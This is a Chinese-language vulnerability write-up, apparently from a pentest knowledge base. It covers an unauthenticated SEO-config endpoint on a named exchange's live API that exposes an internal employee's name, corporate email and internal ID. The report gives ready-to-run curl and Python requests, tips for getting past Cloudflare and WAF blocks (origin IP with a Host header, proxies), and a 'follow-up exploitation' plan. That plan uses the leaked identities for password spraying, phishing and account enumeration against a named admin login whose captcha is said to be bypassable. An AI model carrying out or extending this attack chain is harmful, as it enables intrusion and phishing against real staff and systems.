# bitunix seo runtime 接口匿名泄露内部员工身份信息

## 摘要
`api.bitunix.com` 的 `bitunix-seo-service` 公开路由
`/bitunix-seo-service/api/public/v1/seo/runtime/seo-config` 无需任何认证，
按 `path` 返回 SEO 配置对象。其中 `data.owner` 是一个 **JSON 字符串**，
直接暴露内部运营/编辑人员的真实姓名、企业邮箱与内部 sub 标识。
同响应内 `BasicInfo` / `RobotsSetting` / `SocialMedia` / `StructuredData`
才是页面展示所需的公开 meta，owner 属内部人员身份信息，不应匿名可见。

## 前置条件
- `https://api.bitunix.com` 443 可达。
- 无需 Cookie / Authorization / Token / 会话。
- 本机若有 TUN / fake-IP / 全局代理：curl 加 `--noproxy '*'`，
  requests 用 `trust_env=False` 并显式指定代理，证书异常加 `-k` / `verify=False`，
  否则可能拿到代理拦截页造成误判。

## 复现请求
```http
GET /bitunix-seo-service/api/public/v1/seo/runtime/seo-config?path=%2F&language=en-us&application=web&version=1 HTTP/1.1
Host: api.bitunix.com
User-Agent: curl/8.x
Accept: */*
Connection: close
```

等价命令：
```bash
curl -sk --noproxy '*' -D - \
  'https://api.bitunix.com/bitunix-seo-service/api/public/v1/seo/runtime/seo-config?path=%2F&language=en-us&application=web&version=1'
```

python（requests）：
```python
import requests
s = requests.Session()
s.trust_env = False
URL = ("https://api.bitunix.com/bitunix-seo-service/api/public/v1/seo/runtime/seo-config"
       "?path=%2F&language=en-us&application=web&version=1")
r = s.get(URL, verify=False, timeout=20,
          proxies={"https": "http://<PROXY_HOST>:<PROXY_PORT>"})
print(r.status_code, len(r.content), r.headers.get("Content-Type"))
```

## 实测响应（2026-11-09，HTTP 200 / application/json / 5948B）
```json
{
  "code": "0",
  "msg": "result.success",
  "data": {
    "id": 268,
    "urlPath": "/",
    "slug": "",
    "application": "portal",
    "type": "brand_landing",
    "owner": "{\"name\":\"<内部员工实名>\",\"email\":\"<内部员工>@bitunix.io\",\"sub\":\"<8位内部sub>\"}",
    "finalUrl": "https://www.bitunix.com/",
    "languages": ["ar-ar","de-de","en-us","es-es","fa-pe","fr-fr","hi-in","id-id","it-it","ja-jp","pl-pl","pt-br","pt-pt","ru-ru","th-th","tr-tr","uk-ua","ur-pk","uz-uz","vi-vn","zh-tw"],
    "versionInfo": {"version": "v9", "publishedBy": "system", "publishedAt": "2026-09-14T03:34:05Z"},
    "createdAt": "2026-05-28T02:28:01Z",
    "updatedAt": "2026-09-14T03:33:36Z",
    "BasicInfo":     {"en-us": "{\"title\":\"Bitunix | ...\",\"description\":\"...\",\"keywords\":[...],\"canonical\":\"https://www.bitunix.com/en-us\"}"},
    "RobotsSetting":  {"en-us": "{\"index\":true,\"follow\":true,...}"},
    "SocialMedia":    {"en-us": "{\"ogTitle\":\"...\",\"ogUrl\":\"https://www.bitunix.com\",\"twitterSite\":\"@Bitunix\",...}"},
    "StructuredData": {"en-us": "{\"schemaType\":\"ItemList\",... \"contactPoint\":{\"email\":\"support@bitunix.com\"} ...}"}
  },
  "success": true
}
```
注：owner 中的人员姓名 / 邮箱本地部 / sub 已脱敏；`support@bitunix.com` 为公开客服邮箱，不算泄露。

## 判据
1. HTTP 200，`Content-Type: application/json`，body 顶层 `code == "0"`，`data` 为对象（约 5–6KB）；
2. `data.owner` 是非空 **字符串**，`json.loads(data["owner"])` 后含 `name` / `email` / `sub`，
   且 email 域为企业内部域而非公开客服邮箱；
3. 同响应其它字段均为公开营销 meta，证明 owner 不是页面展示所需。

**负控（必做，排除兜底模板）**
```bash
curl -sk --noproxy '*' \
  'https://api.bitunix.com/bitunix-seo-service/api/public/v1/seo/runtime/seo-config?path=%2Fatxr1234abcd&language=en-us&application=web&version=1'
# -> HTTP 200 / 约 50B
# {"code":"0","msg":"result.success","success":true}
# 无 data 节点 => owner 来自真实配置，不是固定兜底
```

批量/正则自检：把整包 body 落地后扫描邮箱、`LTAI`、`accessKey`、`secret`、`token`、内网 IP、口令类串，
确认只有 owner 内那一个内部邮箱命中（公开客服邮箱除外）。

## 失败时的常见原因
- `path` 未 URL-encode（`/` 未写成 `%2F`）→ 404 / 空 data；
- 缺 `application=web` 或 `version=1` 或 `language` → data 为空；
- 出口被 Cloudflare 挡住，返回 HTML challenge（看 Content-Type + 体积即可分辨）；
- 当前 language 无配置 → `BasicInfo` 为空，换其它语言重试；
- 浏览器 UA 直连 `.com` 域可能命中独立 WAF 页，改用非浏览器 UA / 代理 / 源站 IP + Host 头。

## 影响与后续利用
- 泄露内部运营实名 + 企业邮箱 + 内部 sub（工号/账号维度），可用于口令喷洒、钓鱼、
  管理后台账号枚举。
- 与本目标 bdadmin 管理面联动：`https://bdadmin.bitunix.fun/bd-admin/api/public/v1/login`
  （见 KB 1008，图验门禁可持续绕过），把实名/邮箱作为账号种子。
- 同类产品自查：SEO 微服务常把 CMS 的 `owner/editor/author` 字段原样塞进公开配置接口，
  该字段通常是后台用户对象序列化，值得逐个 SEO/CMS 公开接口检查。

## 证伪条件
若该员工邮箱在真实浏览器前台页面、页面内嵌 SEO JSON 或公开社交渠道本就对外可见，
则属公开信息，不构成泄露。本轮仅经 API 取到，未在公开页面确认其对外可见，故定级 low。